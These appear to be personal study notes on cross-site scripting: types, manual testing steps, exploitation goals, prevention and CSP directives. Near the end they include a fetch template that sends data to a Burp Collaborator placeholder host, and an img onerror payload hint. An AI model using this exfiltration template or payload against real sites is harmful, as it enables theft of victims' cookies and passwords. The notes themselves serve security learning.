Cross-site scripting (XSS) is a web security vulnerability that allows an attacker to inject malicious JavaScript code into a website, causing it to execute in another user's browser.

### XSS types:

- **Reflected cross-site scripting (Reflected XSS)** occurs when user-controlled input is reflected in a website's response without proper sanitization, causing malicious JavaScript to execute in the victim's browser. The attack is usually delivered through a specially crafted malicious link that the victim is tricked into opening. The attacker may then be able to perform actions with the same privileges as the victim user.
  **Manual testing:**
	  - **Test every entry point.** - check all locations where user-controlled input can be supplied, such as URL parameters, request bodies, paths, and headers.
	  - **Submit random alphanumeric values** - send a unique random value and check whether it appears in the response.
	  - **Determine the reflection context** - identify where the input is reflected, for example in HTML, an attribute, or JavaScript.
	  - **Test a candidate payload** - try a simple payload appropriate for the identified context.
	  - **Test alternative payloads** - if the input is filtered or modified, try other suitable variations.
	  - **Test the attack in a browser** - confirm whether the JavaScript actually executes in the browser.

- **Stored cross-site scripting** -  occurs when an application receives data from an untrusted source and includes that data within its later HTTP responses in an unsafe way.
  **Manual testing:**
	- **Identify entry points** - find where attacker-controlled data can enter the application.
	- **Submit a unique test value** - use a random value to track where the data appears later.
	- **Identify exit points** - check later responses and pages where the stored value is displayed.
	- **Confirm the data is stored** - verify that the value persists across different requests.
	- **Determine the output context** - identify whether the value appears in HTML, an attribute, JavaScript, etc.
	- **Test a suitable payload** - try an XSS payload appropriate for that context.
	- **Verify in a browser** - confirm that the JavaScript executes when the stored data is viewed.

- **DOM-based XSS** - happens when JavaScript takes data controlled by the user, for example from the URL, and puts it into an unsafe place such as `innerHTML` or `eval()`.
  **Manual testing:**
	- Check each possible source one by one and test it in the browser’s Developer Tools.
	**Testing HTML sinks:**
	- Inject a unique string into a source.
	- Find it in the DOM using DevTools.
	-  Check its context and try to break out of it.
	-  Remember that URL-encoding can prevent XSS.
	**Testing JavaScript execution sinks:**
	- Find where the source is used in JavaScript.
	- Set breakpoints in DevTools.
	- Trace the input through variables.
	- Check if it reaches a dangerous sink like `eval()`.
	- Inspect the value before it enters the sink.

### reflected XSS vs stored XSS 
- **Reflected XSS** - victim clicks malicious link.
- **Stored XSS** - victim visits a page containing previously stored malicious input.
- **Self-XSS** - victim must manually paste/submit the malicious input themselves.

### Ways to Exploit cross-site scripting
- **Steal cookies** - stealing cookies by sending victim cookies to your own domain
- **capture passwords** - create a password input, reading out the auto-filled password, and send it to your own domain
- **bypass CSRF protections** - use XSS to read the victim's CSRF token from the page and then send a valid request using that token

## How to prevent XSS attacks
In general, effectively preventing XSS vulnerabilities is likely to involve a combination of the following measures:
- **Filter input on arrival.** - check user input and reject invalid or dangerous data
- **Encode data on output.** - encode user data so browsers treat it as text, not executable code.
- **Use appropriate response headers.** - use `Content-Type` and `X-Content-Type-Options` to prevent browsers from interpreting files incorrectly.
- **Content Security Policy.** - restrict which scripts can run to reduce the impact of XSS attacks.

### What is CSP
CSP(content security policy) is a browser security mechanism that aims to mitigate XSS and some other attacks. It works by restricting the resources (such as scripts and images) that a page can load and restricting whether a page can be framed by other pages. Relaying only on specific domain safe because third parties can get content onto their domains.
Example:
 `Content-Security-Policy: script-src 'self | <define specific domain>'`
- `default-src 'none'`- blocks loading external img and scripts
- `base-uri 'none'` - blocks using `<base>` to change base url
- `img-src 'self'`-  allows images to be loaded from the same origin as the page itself
How to whitelist specific domain:
- The CSP directive can specify a hash of the contents of the trusted script.
- The CSP directive can specify a nonce (a random value) and the same value must be used in the tag that loads a script.
**many CSPs do allow image requests.**

**Clickjacking** - an attack where a user is tricked into clicking hidden elements on a website, usually embedded in an invisible iframe, while believing they are clicking something else.

### Cross-site scripting (XSS) cheat sheet:
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

**javaScript fetch:**
<script> 
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', { 
method: 'POST', 
mode: 'no-cors', 
body: <body>
}); 
</script>


`accesskey` - xss vulnerability in cannonical link tag


**main sinks that can lead to DOM-XSS vulnerabilities:**
*document.write()* 
*document.writeln()* 
*document.domain* 
*element.innerHTML* - does not accept onload or `<script>` instead use `<img src=1 onerror=...>`
*element.outerHTML* 
*element.insertAdjacentHTML* 
*element.onevent*

**JQuery sinks that can lead to DOM-XSS vulnerabilities:**
*add()* 
*after()* 
*append()* 
*animate()*
*insertAfter()* 
*insertBefore()* 
*before()* 
*html()* 
*prepend()* 
*replaceAll()* 
*replaceWith()* 
*wrap()* 
*wrapInner()* 
*wrapAll()* 
*has()* 
*constructor()* 
*init()* 
*index()* 
*jQuery.parseHTML()* 
*$.parseHTML()*

**Important CSP directives**
`script-src 'self'` - allows external JavaScript from the same origin, but blocks inline JavaScript unless separately permitted.
`script-src 'none'` - blocks JavaScript execution governed by this directive.
`script-src-elem` - controls JavaScript loaded or executed through `<script>` elements.
`script-src-attr` - controls inline JavaScript event handlers, such as `onclick`.
`connect-src` - restricts connections made using `fetch()`, XMLHttpRequest, WebSocket, etc. `form-action 'self'` - restricts where HTML forms can submit data.
`frame-ancestors 'none'` -  prevents other pages from embedding the page in an iframe.
`frame-src` - controls which pages can be loaded inside iframes.
`object-src 'none'` - blocks plugins and embedded object resources.

**Important CSP keywords**
`'self'` - allows resources from the same origin.
`'none'` - blocks all sources for the specified directive.
`'unsafe-inline'` - permits inline JavaScript when effective; weakens XSS protection.
`'unsafe-eval'` - permits dangerous string-to-code execution methods such as `eval()`.
`'nonce-<random-value>'` - allows scripts with a matching nonce.
`'sha256-<hash>'` - allows scripts whose contents match the specified hash.
`'strict-dynamic'` - allows scripts trusted by a nonce or hash to load additional scripts dynamically.

